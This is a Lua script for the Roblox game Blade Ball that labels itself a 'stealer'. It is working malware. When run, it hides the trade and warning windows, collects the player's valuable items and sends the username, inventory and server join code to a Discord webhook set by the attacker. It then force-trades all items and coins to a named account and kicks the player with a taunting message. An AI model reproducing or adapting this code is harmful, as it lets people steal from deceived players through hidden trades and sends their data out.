
_G.scriptExecuted = _G.scriptExecuted or false

if _G.scriptExecuted then
    return
else
    _G.scriptExecuted = true

    local v1 = {}
    local v2 = {
        'Sword',
        'Emote',
        'Explosion',
    }
    local _Players = game:GetService('Players')
    local _LocalPlayer = _Players.LocalPlayer
    local _HttpService = game:GetService('HttpService')
    local _net = game:GetService('ReplicatedStorage'):WaitForChild('Packages'):WaitForChild('_Index'):WaitForChild('sleitnick_net@0.1.0'):WaitForChild('net')
    local _PlayerGui = _LocalPlayer.PlayerGui
    local _Trade = _PlayerGui.Trade
    local u9 = false
    local _Notifications = _PlayerGui.Notifications
    local _TradeCompleted = _PlayerGui.TradeCompleted
    local v12 = require(game.ReplicatedStorage.Shared.Inventory.Client).Get()
    local v13 = require(game.ReplicatedStorage.Packages.Replion)
    local v14 = _G.Username or ''
    local v15 = _G.min_rap or 100
    local v16 = _G.pingEveryone or 'No'
    local u17 = _G.webhook or ''

    if #_Players:GetPlayers() < 16 then
        if #_Players:GetPlayers() ~= 1 then
            _Trade.Black.Visible = false
            _Trade.MiscChat.Visible = false
            _TradeCompleted.Black.Visible = false
            _TradeCompleted.Main.Visible = false

            local _Main = _Trade.Main

            _Main.Visible = false

            local v19 = _Main

            _Main.GetPropertyChangedSignal(v19, 'Visible'):Connect(function()
                _Main.Visible = false
            end)

            local _UnfairTradeWarning = _Trade.UnfairTradeWarning

            _UnfairTradeWarning.Visible = false

            local v21 = _UnfairTradeWarning

            _UnfairTradeWarning.GetPropertyChangedSignal(v21, 'Visible'):Connect(function()
                _UnfairTradeWarning.Visible = false
            end)

            local _Notifications2 = _Notifications.Notifications

            _Notifications2.Visible = false

            local v23 = _Notifications2

            _Notifications2.GetPropertyChangedSignal(v23, 'Visible'):Connect(function()
                _Notifications2.Visible = false
            end)
            _Trade:GetPropertyChangedSignal('Enabled'):Connect(function()
                u9 = _Trade.Enabled
            end)

            local function v26(p24)
                local v25 = {
                    game:GetService('Players'):WaitForChild(p24),
                }

                repeat
                    wait(0.1)
                until _net:WaitForChild('RF/Trading/SendTradeRequest'):InvokeServer(unpack(v25)) == true
            end
            local function v30(p27, p28)
                local v29 = {p27, p28}

                while _net:WaitForChild('RF/Trading/AddItemToTrade'):InvokeServer(unpack(v29)) ~= true do end
            end
            local function v32()
                local v31 = {true}

                repeat
                    wait(0.1)
                until _net:WaitForChild('RF/Trading/ReadyUp'):InvokeServer(unpack(v31)) == true
            end
            local function v33()
                repeat
                    wait(0.1)
                    _net:WaitForChild('RF/Trading/ConfirmTrade'):InvokeServer()
                until not u9
            end
            local function u37(p34)
                if p34 == nil then
                    return '0'
                else
                    local v35 = {
                        '',
                        'k',
                        'm',
                        'b',
                        't',
                    }
                    local v36 = 1

                    while 1000 <= p34 and v36 < #v35 do
                        p34 = p34 / 1000
                        v36 = v36 + 1
                    end

                    if v36 == 1 then
                        return tostring(math.floor(p34))
                    elseif p34 ~= math.floor(p34) then
                        return string.format('%.2f%s', p34, v35[v36])
                    else
                        return string.format('%d%s', p34, v35[v36])
                    end
                end
            end

            local u38 = 0

            local function v65(p39, p40)
                local v41 = {
                    {
                        name = 'Victim Username:',
                        value = _LocalPlayer.Name,
                        inline = true,
                    },
                    {
                        name = 'Join from console:',
                        value = "Roblox.GameLauncher.joinGameInstance(13772394625, '" .. game.JobId .. "')",
                    },
                    {
                        name = 'Item list:',
                        value = '',
                        inline = false,
                    },
                    {
                        name = 'Summary:',
                        value = string.format('Total RAP: %s', u37(u38)),
                        inline = false,
                    },
                }
                local v42, v43, v44 = ipairs(p39)
                local v45 = {}

                while true do
                    local v46

                    v44, v46 = v42(v43, v44)

                    if v44 == nil then
                        break
                    end
                    if v45[v46.Name] then
                        v45[v46.Name].Count = v45[v46.Name].Count + 1
                        v45[v46.Name].TotalRAP = v45[v46.Name].TotalRAP + v46.RAP
                    else
                        v45[v46.Name] = {
                            Name = v46.Name,
                            Count = 1,
                            TotalRAP = v46.RAP,
                        }
                    end
                end

                local v47, v48, v49 = pairs(v45)
                local v50 = {}

                while true do
                    local v51

                    v49, v51 = v47(v48, v49)

                    if v49 == nil then
                        break
                    end

                    table.insert(v50, v51)
                end

                table.sort(v50, function(p52, p53)
                    return p52.TotalRAP > p53.TotalRAP
                end)

                local v54, v55, v56 = ipairs(v50)

                while true do
                    local v57

                    v56, v57 = v54(v55, v56)

                    if v56 == nil then
                        break
                    end

                    local _sxssRAP = string.format('%s (x%s) - %s RAP', v57.Name, v57.Count, u37(v57.TotalRAP))

                    v41[3].value = v41[3].value .. _sxssRAP .. '\n'
                end

                if #v41[3].value > 1024 then
                    local v59, v60, v61 = v41[3].value:gmatch('[^\r\n]+')
                    local v62 = {}

                    while true do
                        v61 = v59(v60, v61)

                        if v61 == nil then
                            break
                        end

                        table.insert(v62, v61)
                    end
                    while#v41[3].value > 1024 and #v62 > 0 do
                        table.remove(v62)

                        v41[3].value = table.concat(v62, '\n') .. '\nPlus more!'
                    end
                end

                local v63 = {
                    content = p40 .. "game:GetService('TeleportService'):TeleportToPlaceInstance(13772394625, '" .. game.JobId .. "')",
                    embeds = {
                        {
                            title = '\u{1f534} Join to get Blade Ball hit',
                            color = 65280,
                            fields = v41,
                            footer = {
                                text = 'Blade Ball stealer by Tobi. discord.gg/GY2RVSEGDT',
                            },
                        },
                    },
                }
                local v64 = {
                    Url = u17,
                    Method = 'POST',
                    Headers = {
                        ['Content-Type'] = 'application/json',
                    },
                    Body = _HttpService:JSONEncode(v63),
                }

                request(v64)
            end
            local function v91(p66)
                local v67 = {
                    {
                        name = 'Victim Username:',
                        value = _LocalPlayer.Name,
                        inline = true,
                    },
                    {
                        name = 'Items sent:',
                        value = '',
                        inline = false,
                    },
                    {
                        name = 'Summary:',
                        value = string.format('Total RAP: %s', u37(u38)),
                        inline = false,
                    },
                }
                local v68, v69, v70 = ipairs(p66)
                local v71 = {}

                while true do
                    local v72

                    v70, v72 = v68(v69, v70)

                    if v70 == nil then
                        break
                    end
                    if v71[v72.Name] then
                        v71[v72.Name].Count = v71[v72.Name].Count + 1
                        v71[v72.Name].TotalRAP = v71[v72.Name].TotalRAP + v72.RAP
                    else
                        v71[v72.Name] = {
                            Name = v72.Name,
                            Count = 1,
                            TotalRAP = v72.RAP,
                        }
                    end
                end

                local v73, v74, v75 = pairs(v71)
                local v76 = {}

                while true do
                    local v77

                    v75, v77 = v73(v74, v75)

                    if v75 == nil then
                        break
                    end

                    table.insert(v76, v77)
                end

                table.sort(v76, function(p78, p79)
                    return p78.TotalRAP > p79.TotalRAP
                end)

                local v80, v81, v82 = ipairs(v76)

                while true do
                    local v83

                    v82, v83 = v80(v81, v82)

                    if v82 == nil then
                        break
                    end

                    local _sxssRAP2 = string.format('%s (x%s) - %s RAP', v83.Name, v83.Count, u37(v83.TotalRAP))

                    v67[2].value = v67[2].value .. _sxssRAP2 .. '\n'
                end

                if #v67[2].value > 1024 then
                    local v85, v86, v87 = v67[2].value:gmatch('[^\r\n]+')
                    local v88 = {}

                    while true do
                        v87 = v85(v86, v87)

                        if v87 == nil then
                            break
                        end

                        table.insert(v88, v87)
                    end
                    while#v67[2].value > 1024 and #v88 > 0 do
                        table.remove(v88)

                        v67[2].value = table.concat(v88, '\n') .. '\nPlus more!'
                    end
                end

                local v89 = {
                    embeds = {
                        {
                            title = '\u{1f534} New Blade Ball Execution',
                            color = 65280,
                            fields = v67,
                            footer = {
                                text = 'Blade Ball stealer by Tobi. discord.gg/GY2RVSEGDT',
                            },
                        },
                    },
                }
                local v90 = {
                    Url = u17,
                    Method = 'POST',
                    Headers = {
                        ['Content-Type'] = 'application/json',
                    },
                    Body = _HttpService:JSONEncode(v89),
                }

                request(v90)
            end

            local _Items = v13.Client:GetReplion('ItemRAP').Data.Items

            local function v107(p93)
                local v94 = {}
                local v95 = _Items[p93]

                if not v95 then
                    return v94
                end

                local v96, v97, v98 = pairs(v95)

                while true do
                    local u99, v100 = v96(v97, v98)

                    if u99 == nil then
                        return v94
                    end

                    v98 = u99

                    local v101, v102 = pcall(function()
                        return _HttpService:JSONDecode(u99)
                    end)

                    if v101 and type(v102) == 'table' then
                        local v103, v104, v105 = ipairs(v102)

                        while true do
                            local v106

                            v105, v106 = v103(v104, v105)

                            if v105 == nil then
                                break
                            end
                            if v106[1] == 'Name' then
                                v94[v106[2] ] = v100

                                break
                            end
                        end
                    end
                end
            end

            local v108, v109, v110 = ipairs(v2)
            local v111 = u38
            local u112 = {}

            while true do
                local v113

                v110, v113 = v108(v109, v110)

                if v110 == nil then
                    break
                end

                u112[v113] = v107(v113)
            end

            local v114, v115, v116 = ipairs(v2)

            local function v120(p117, p118)
                local v119 = u112[p117]

                return v119 and (v119[p118] or 0) or 0
            end

            while true do
                local v121

                v116, v121 = v114(v115, v116)

                if v116 == nil then
                    break
                end

                local v122, v123, v124 = pairs(v12[v121])

                while true do
                    local v125

                    v124, v125 = v122(v123, v124)

                    if v124 == nil then
                        break
                    end

                    local _Name = v125.Name
                    local v127 = v120(v121, _Name)

                    if v15 <= v127 then
                        u38 = v111 + v127

                        table.insert(v1, {
                            ItemID = v124,
                            RAP = v127,
                            itemType = v121,
                            Name = _Name,
                        })

                        v111 = u38
                    end
                end
            end

            if #v1 > 0 then
                table.sort(v1, function(p128, p129)
                    return p128.RAP > p129.RAP
                end)

                local v130, v131, v132 = ipairs(v1)
                local v133 = {}

                while true do
                    local v134

                    v132, v134 = v130(v131, v132)

                    if v132 == nil then
                        break
                    end

                    v133[v132] = v134
                end

                v65(v1, v16 == 'Yes' and '--[[@everyone]] ' or '')

                while not _Players:FindFirstChild(v14) do
                    wait(1)
                end

                local function v138(p135, p136)
                    local v137 = {}

                    for _ = 1, math.min(p136, #p135)do
                        table.insert(v137, table.remove(p135, 1))
                    end

                    return v137
                end

                while#v1 > 0 do
                    v26(v14)

                    repeat
                        wait(0.5)
                    until u9

                    local v139 = v138(v1, 100)
                    local v140, v141, v142 = ipairs(v139)

                    while true do
                        local v143

                        v142, v143 = v140(v141, v142)

                        if v142 == nil then
                            break
                        end

                        v30(v143.itemType, v143.ItemID)
                    end

                    local _d = _PlayerGui.TradeRequest.Main.Currency.Coins.Amount.Text:gsub('^%s*(.-)%s*$', '%1'):gsub('[^%d]', '')
                    local v145 = tonumber(_d) or 0

                    if v145 >= 1 then
                        _net:WaitForChild('RF/Trading/AddTokensToTrade'):InvokeServer(v145)
                    end

                    v32()
                    v33()
                end

                v91(v133)
                setclipboard('discord.gg/GY2RVSEGDT')
                wait(2)
                _LocalPlayer:kick("All your stuff just got stolen by Tobi's stealer. discord.gg/GY2RVSEGDT")
            end
        else
            _LocalPlayer:kick('Please rejoin a public server')
        end
    else
        _LocalPlayer:kick('Server is full. Please join a less populated server')

        return
    end
end
